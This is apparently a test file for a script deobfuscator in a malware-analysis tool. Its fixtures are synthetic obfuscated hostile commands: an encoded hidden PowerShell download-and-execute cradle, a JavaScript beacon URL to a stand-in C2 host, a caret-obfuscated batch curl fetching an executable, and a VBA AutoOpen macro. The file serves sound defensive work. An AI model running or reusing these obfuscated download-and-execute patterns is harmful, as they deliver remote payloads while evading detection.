import { describe, it } from "node:test";
import assert from "node:assert/strict";

import { deobfuscateScript } from "../src/analysis/deobfuscator.js";

describe("Multi-layer Script Deobfuscator", () => {
  it("deobfuscates synthetic multi-layer PowerShell EncodedCommand", () => {
    const innerScript =
      'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.42/stage2.ps1")';
    const b64 = Buffer.from(innerScript, "utf16le").toString("base64");
    const outerPs = `powershell.exe -NoP -W Hidden -EncodedCommand ${b64}`;

    const res = deobfuscateScript(outerPs, "powershell");
    assert.equal(res.language, "powershell");
    assert.ok(res.steps.length >= 1);
    assert.ok(res.deobfuscatedText.includes("198.51.100.42"));
    assert.ok(res.extractedUrls.some((u) => u.includes("198.51.100.42")));
  });

  it("strips PowerShell obfuscation backticks while preserving valid escape sequences", () => {
    const ps = 'I`E`X ("line1`nline2`t " + "ht" + "tp://198.51.100.10/a")';
    const res = deobfuscateScript(ps, "powershell");
    assert.ok(res.deobfuscatedText.includes("IEX"));
    assert.ok(res.deobfuscatedText.includes("`n"), "Must preserve `n escape");
    assert.ok(res.deobfuscatedText.includes("`t"), "Must preserve `t escape");
    assert.ok(res.extractedUrls.some((u) => u.includes("198.51.100.10/a")));
  });

  it("resolves PowerShell format operator (-f) and [char[]] arrays", () => {
    const ps = `powershell -Command $c = [char[]](104,116,116,112); $u = "{1}{0}" -f "bar","foo"`;
    const res = deobfuscateScript(ps, "powershell");
    assert.ok(res.deobfuscatedText.includes('"http"'));
    assert.ok(res.deobfuscatedText.includes('"foobar"'));
  });

  it("deobfuscates JavaScript atob, decimal/hex String.fromCharCode, and escapes", () => {
    const payload = Buffer.from("https://c2.example.invalid/beacon", "utf8").toString("base64");
    const js = [
      `const u = atob("${payload}");`,
      `const k = String.fromCharCode(0x68, 0x74, 0x74, 0x70);`,
      `const s = "\\x65\\x76\\x69\\x6c";`,
    ].join(" ");

    const res = deobfuscateScript(js, "javascript");
    assert.equal(res.language, "javascript");
    assert.ok(res.deobfuscatedText.includes("https://c2.example.invalid/beacon"));
    assert.ok(res.deobfuscatedText.includes('"http"'));
    assert.ok(res.deobfuscatedText.includes("evil"));
  });

  it("deobfuscates Batch caret obfuscation and environment variable slicing", () => {
    const bat = [
      "@echo off",
      "set a=http://203.0.113.77/drop.exe",
      "c^u^r^l %a:~0,4%://203.0.113.77/drop.exe",
    ].join("\n");

    const res = deobfuscateScript(bat, "batch");
    assert.equal(res.language, "batch");
    assert.ok(res.deobfuscatedText.includes("curl http://203.0.113.77/drop.exe"));
  });

  it("deobfuscates VBA Chr(), StrReverse(), and & concatenation", () => {
    const vba = [
      "Sub AutoOpen()",
      '  Dim x: x = StrReverse("exe.dolyap") & Chr(46) & "bat"',
      "End Sub",
    ].join("\n");

    const res = deobfuscateScript(vba, "vba");
    assert.equal(res.language, "vba");
    assert.ok(res.deobfuscatedText.includes('"paylod.exe.bat"'));
  });
});
